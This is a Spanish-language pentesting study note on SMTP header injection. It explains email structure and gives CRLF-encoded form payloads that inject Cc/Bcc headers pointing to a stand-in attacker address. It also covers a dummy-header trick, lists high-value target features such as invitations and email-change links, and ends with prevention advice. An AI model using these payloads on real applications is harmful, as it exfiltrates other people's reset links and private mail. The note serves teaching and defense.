---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - HTTP/CRLF
Descripción: "La SMTP Header Injection (o *Email Injection*) aplica la CRLF injection al correo"
Fecha de actualización: 2026-12-18
Nota previa: "[[03 - HTTP Response Splitting]]"
Nota siguiente: "[[05 - Prevención y herramientas de CRLF]]"
Area: "[[HTTP Attacks.base|HTTP Attacks]]"
---

La **SMTP Header Injection** (o *Email Injection*) aplica la [[01 - Introducción a CRLF Injection|CRLF injection]] al correo. `SMTP` estructura los emails como HTTP —una sección de cabeceras y un cuerpo, separados por líneas— así que si una app refleja input del usuario en una cabecera SMTP (típicamente el remitente o el asunto) sin sanear, <mark style="background: #ADCCFFA6;">el atacante inyecta cabeceras SMTP arbitrarias</mark>.

# Estructura de un email SMTP

```smtp
From: webmaster@smtpinjection.htb
To: admin@smtpinjection.htb
Cc: otro@test.htb
Subject: Testmail

Lorem ipsum dolor sit amet...
.
```

Cabeceras separadas por `CRLF`, una línea en blanco, el cuerpo, y una línea con solo un `.` que termina el mensaje. Las cabeceras que interesan al atacante:

| Cabecera | Uso abusable |
| - | - |
| `From` / `Reply-To` | Spoofing del remitente (phishing) |
| `To` / `Cc` / `Bcc` | <mark style="background: #FFB86CA6;">Añadirte como destinatario para **exfiltrar** el correo</mark> |
| `Subject` | Punto de inyección frecuente |

# Identificación

Un formulario de contacto envía un email al admin, reflejando tu dirección en `From` y tu mensaje en el cuerpo. Se prueba inyectando CRLF en el campo email:

```http
POST /contact.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

name=evilhacker&email=evil@attacker.htb%0d%0aTestheader:%20Testvalue&phone=123&message=Hi
```

Si el email resultante contiene `Testheader: Testvalue`, hay inyección.

# Explotación

**Exfiltrar el correo (Cc/Bcc).** En real no ves el email generado, así que <mark style="background: #FF5582A6;">te añades como destinatario</mark> para recibirlo — con todo su contenido confidencial:

```http
name=evilhacker&email=evil@attacker.htb%0d%0aCc:%20evil@attacker.htb&phone=123&message=Hi
```

<mark style="background: #FFB86CA6;">Si el correo lleva información sensible (un token, un reset, datos internos), aterriza en tu bandeja</mark>. Con `Bcc` lo haces sin que el destinatario original lo note.

**Spam / mail relay.** Metiendo una lista enorme de destinatarios en `To`/`Cc`/`Bcc` y repitiendo la petición, conviertes el servidor en un relay de spam.

> [!warning] El truco del dummy header
> A veces la app **añade datos** después de tu punto de inyección. Si tu `name` va al `Subject` como `You received a message from <name>!`, ese `!` se pega a tu payload y **invalida** el `Cc` inyectado. La solución: <mark style="background: #FF5582A6;">inyecta una cabecera **dummy** después de tu payload</mark> para que absorba lo que se añada:
> ```http
> email=evil%40attacker.htb%0d%0aCc:%20evil@attacker.htb%0d%0aDummyheader:%20abc
> ```
> El `!` sobrante cae en `Dummyheader` en vez de romper tu `Cc`.

# Dónde buscarlo hoy

El formulario de contacto es el ejemplo didáctico, pero los puntos de inyección rentables en 2026 son otros, porque son los que mandan correo **con contenido valioso**:

| Superficie | Qué correo genera | Por qué interesa |
| - | - | - |
| **Invitar a un compañero / compartir** | invitación con enlace de registro o acceso | <mark style="background: #FFB86CA6;">Un `Bcc` te da el enlace de acceso a un tenant ajeno</mark> |
| **"Enviar a un amigo" / compartir informe** | el contenido del recurso | Exfiltración directa de datos |
| **Cambio de email** | enlace de confirmación | Toma de control de la cuenta |
| **Facturas y recibos automáticos** | datos de pago | Fuga de PII |
| **Notificaciones con nombre de usuario** | el `Subject` suele contener el nombre | Punto de inyección que nadie valida, porque "es solo el nombre" |

<mark style="background: #FF5582A6;">El patrón a buscar: cualquier campo que tú controlas y que **aparece en el asunto o en el remitente** de un correo que recibe otra persona</mark>. Si el nombre de tu perfil sale en el `Subject` de un email al admin, ese nombre es un punto de inyección de cabeceras SMTP.

> [!example]+ Verificar sin un servidor de correo propio
> No necesitas montar infraestructura. Dos vías:
> - Un servicio de **catch-all** desechable (`*.mailinator.com` y equivalentes) como destino del `Cc`/`Bcc`. Suficiente para la PoC.
> - Un **Burp Collaborator**, que registra también la resolución DNS: aunque el correo no llegue, la consulta DNS del dominio ya prueba que el MTA intentó entregarlo.
>
> Y el indicador más barato de todos: <mark style="background: #FFB8EBA6;">si la app devuelve un error distinto al inyectar `%0d%0a` que al inyectar texto normal</mark>, hay validación específica de CRLF — lo que confirma que el campo llega a una cabecera.

# Prevención

- **El clásico que sigue vivo**: `PHP mail()` con cabeceras en el parámetro `additional_headers` construido a mano con input del usuario. Es el vector histórico y aún presente en formularios "contáctanos".
- **Rechazar `CR`/`LF`** en todos los campos que vayan a cabeceras SMTP. Rechazar, no sanear: un email con un salto de línea dentro es inválido, no hay nada que arreglar.
- **Usar librerías que separan cabeceras de valores** en vez de concatenar. <mark style="background: #FFB8EBA6;">**SwiftMailer está descontinuado** desde 2021</mark>: su sucesor es **Symfony Mailer**. Las vigentes hoy: `PHPMailer` (PHP), `Symfony Mailer` (PHP), `Nodemailer` (Node), `smtplib` + `email.message.EmailMessage` (Python, que codifica las cabeceras correctamente a diferencia de construir el mensaje como cadena).
- **Validar el formato del email** con la función del framework, no con una regex propia.

> [!info]+ Por qué una librería no basta por sí sola
> Que uses PHPMailer no te protege si le pasas el valor por el camino equivocado. `setFrom()` valida y lanza excepción ante un CRLF; pero `addCustomHeader()` con una cadena concatenada vuelve a abrir el agujero. <mark style="background: #8000E1A6;">La protección viene de usar la API **estructurada** (un método por cabecera), no de tener la librería instalada</mark>.

La caza y las herramientas para todos los vectores CRLF se recogen en [[05 - Prevención y herramientas de CRLF]].

## Referencias

- [OWASP WSTG — Testing for IMAP/SMTP Injection](https://owasp.org/www-project-web-security-testing-guide/)
- [Acunetix — Email Header Injection](https://www.acunetix.com/blog/articles/email-header-injection/)
